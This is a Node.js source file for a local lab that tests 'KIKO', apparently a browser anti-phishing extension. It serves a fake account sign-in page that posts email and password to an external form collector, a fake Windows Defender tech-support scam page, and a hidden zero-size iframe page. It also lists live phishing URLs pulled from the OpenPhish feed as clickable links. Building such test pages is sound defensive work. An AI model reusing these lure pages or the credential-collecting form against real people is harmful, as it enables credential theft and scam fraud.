// KIKO Test Suite Server: A safe local lab to test KIKO against realistic bad sites
// Usage: npm run lab (defaults to port 3333; override with PORT)
const http = require('http');

const PORT = process.env.PORT || 3333;

const PAGES = {
  '/': `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>KIKO Testing Lab</title>
  <style>
    body { font-family: system-ui, -apple-system, sans-serif; max-width: 760px; margin: 40px auto; padding: 0 20px; color: #14213d; line-height: 1.5; background: #f8faff; }
    h1 { color: #2f6bff; margin-bottom: 4px; }
    .card { background: #fff; border: 1px solid #dde6fb; border-radius: 16px; padding: 18px 22px; margin: 16px 0; box-shadow: 0 2px 8px rgba(0,0,0,0.04); }
    .card h2 { margin-top: 0; font-size: 18px; }
    .btn { display: inline-block; background: #2f6bff; color: #fff; padding: 8px 16px; border-radius: 10px; text-decoration: none; font-weight: 700; font-size: 14px; margin-top: 8px; }
    .btn.danger { background: #d92d20; }
    .btn.warn { background: #f79009; }
    .badge { font-size: 12px; font-weight: 700; padding: 2px 8px; border-radius: 6px; background: #eaf0ff; color: #2f6bff; }
    ul { padding-left: 20px; }
    li { margin: 6px 0; }
    code { background: #eef1f6; padding: 2px 6px; border-radius: 4px; font-size: 13px; }
  </style>
</head>
<body>
  <h1>🧪 KIKO Testing Lab</h1>
  <p>Safely test KIKO's threat intelligence, heuristics, animations, and warning overlay.</p>

  <div class="card">
    <h2>1. Live Real-World Threats <span class="badge">OpenPhish & PhishUnt Feeds</span></h2>
    <p>KIKO automatically syncs live threat lists on-device. You can test actual live reported phishing addresses or inspect current samples:</p>
    <a href="/live-feed-samples" class="btn">View Current Live Phishing Samples</a>
  </div>

  <div class="card">
    <h2>2. Simulated Phishing: Credential Harvesting <span class="badge">Caution / Danger</span></h2>
    <p>A fake account sign-in page asking for a password and submitting it to an external webhook collector.</p>
    <a href="/fake-login" class="btn danger" target="_blank">Open Phishing Simulation →</a>
  </div>

  <div class="card">
    <h2>3. Urgent Scam: Tech Support Lockout <span class="badge">Caution</span></h2>
    <p>Simulates urgent panic engineering: "Security Alert: Virus detected! Call immediately."</p>
    <a href="/tech-support-scam" class="btn warn" target="_blank">Open Scam Simulation →</a>
  </div>

  <div class="card">
    <h2>4. Hidden Malicious Iframe <span class="badge">Caution</span></h2>
    <p>A normal-looking page silently loading a hidden 0x0 foreign frame.</p>
    <a href="/hidden-frame" class="btn warn" target="_blank">Open Hidden Frame Test →</a>
  </div>

  <div class="card">
    <h2>5. Official Industry Test Pages <span class="badge">AMTSO Standard</span></h2>
    <p>The Anti-Malware Testing Standards Organization provides official safe test pages:</p>
    <ul>
      <li><a href="https://www.amtso.org/feature-settings-check-phishing-page/" target="_blank">AMTSO Phishing Detection Test Page</a></li>
      <li><a href="http://wicar.org/test-malware.html" target="_blank">WICAR Malware & Exploit Test Site</a></li>
    </ul>
  </div>
</body>
</html>`,

  '/fake-login': `<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <title>Account Security Verification - Sign In</title>
  <style>
    body { font-family: system-ui; max-width: 380px; margin: 60px auto; padding: 24px; border: 1px solid #ccc; border-radius: 12px; }
    input { width: 100%; box-sizing: border-box; padding: 10px; margin: 8px 0 16px; border: 1px solid #aaa; border-radius: 6px; }
    button { width: 100%; padding: 12px; background: #0070ba; color: #fff; border: 0; border-radius: 6px; font-weight: bold; cursor: pointer; }
  </style>
</head>
<body>
  <h2>Urgent: Verify Your Account</h2>
  <p>Please enter your email and password to prevent account suspension.</p>
  <form action="https://formspree.io/f/fake_exfiltration_test" method="POST">
    <label>Email Address</label>
    <input type="email" name="user" required>
    <label>Password</label>
    <input type="password" name="pass" required>
    <button type="submit">Verify Now</button>
  </form>
</body>
</html>`,

  '/tech-support-scam': `<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <title>WARNING: VIRUS DETECTED - Windows Defender Alert</title>
  <style>
    body { background: #0b1a30; color: #fff; font-family: system-ui; text-align: center; padding: 60px 20px; }
    .alert-box { background: #d92d20; padding: 20px; border-radius: 12px; max-width: 500px; margin: 0 auto; }
    h1 { font-size: 24px; }
    .phone { font-size: 28px; font-weight: bold; color: #ffeb3b; margin: 16px 0; }
  </style>
</head>
<body>
  <div class="alert-box">
    <h1>CRITICAL SECURITY ALERT: Virus Detected</h1>
    <p>Your computer is locked due to suspicious activity. Unauthorized access detected.</p>
    <div class="phone">Call Toll-Free: 1-800-555-0199</div>
    <p>Do not close this window or restart your computer. Immediate action required.</p>
  </div>
</body>
</html>`,

  '/hidden-frame': `<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <title>Welcome to Clean Media</title>
</head>
<body>
  <h1>Clean Media Article</h1>
  <p>This page appears innocent, but embeds a hidden tracking frame from an external origin.</p>
  <iframe src="https://example.com" style="display:none;width:0;height:0;"></iframe>
</body>
</html>`
};

const server = http.createServer(async (req, res) => {
  if (req.url === '/live-feed-samples') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    try {
      const response = await fetch('https://openphish.com/feed.txt');
      const text = await response.text();
      const urls = text.trim().split('\n').filter(Boolean).slice(0, 15);
      res.end(`<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <title>Live OpenPhish Feed Samples</title>
  <style>
    body { font-family: system-ui; max-width: 800px; margin: 40px auto; padding: 0 20px; line-height: 1.6; }
    h1 { color: #d92d20; }
    .note { background: #fff4e0; border-left: 4px solid #f79009; padding: 12px; margin-bottom: 20px; }
    ul { word-break: break-all; }
    li { margin: 10px 0; }
    a.btn { display: inline-block; background: #2f6bff; color: #fff; padding: 8px 14px; border-radius: 8px; text-decoration: none; font-weight: 700; margin-top: 14px; }
  </style>
</head>
<body>
  <h1>⚠️ Current Live Phishing Samples (OpenPhish)</h1>
  <div class="note">
    <b>Testing note:</b> These are active, verified malicious URLs reported in the last few hours.
    Because KIKO has synced this threat list, opening any of these in Chrome with KIKO active will immediately trigger KIKO's panic warning overlay and badge.
  </div>
  <ul>
    ${urls.map(u => `<li><code>${u}</code> <a href="${u}" target="_blank" rel="noopener noreferrer" style="color:#d92d20;font-weight:bold;margin-left:8px;">[Test in New Tab]</a></li>`).join('')}
  </ul>
  <a href="/" class="btn">← Back to Lab</a>
</body>
</html>`);
    } catch (err) {
      res.end(`<h1>Error loading live feed</h1><p>${err.message}</p><a href="/">Back</a>`);
    }
    return;
  }

  const content = PAGES[req.url] || '<h1>404 Not Found</h1><a href="/">Back</a>';
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end(content);
});

server.listen(PORT, () => {
  console.log(`\n======================================================`);
  console.log(`🚀 KIKO Testing Lab running at: http://localhost:${PORT}`);
  console.log(`   - Live threat feed samples:  http://localhost:${PORT}/live-feed-samples`);
  console.log(`   - Simulated Phishing:        http://localhost:${PORT}/fake-login`);
  console.log(`   - Tech Support Scam:         http://localhost:${PORT}/tech-support-scam`);
  console.log(`======================================================\n`);
});
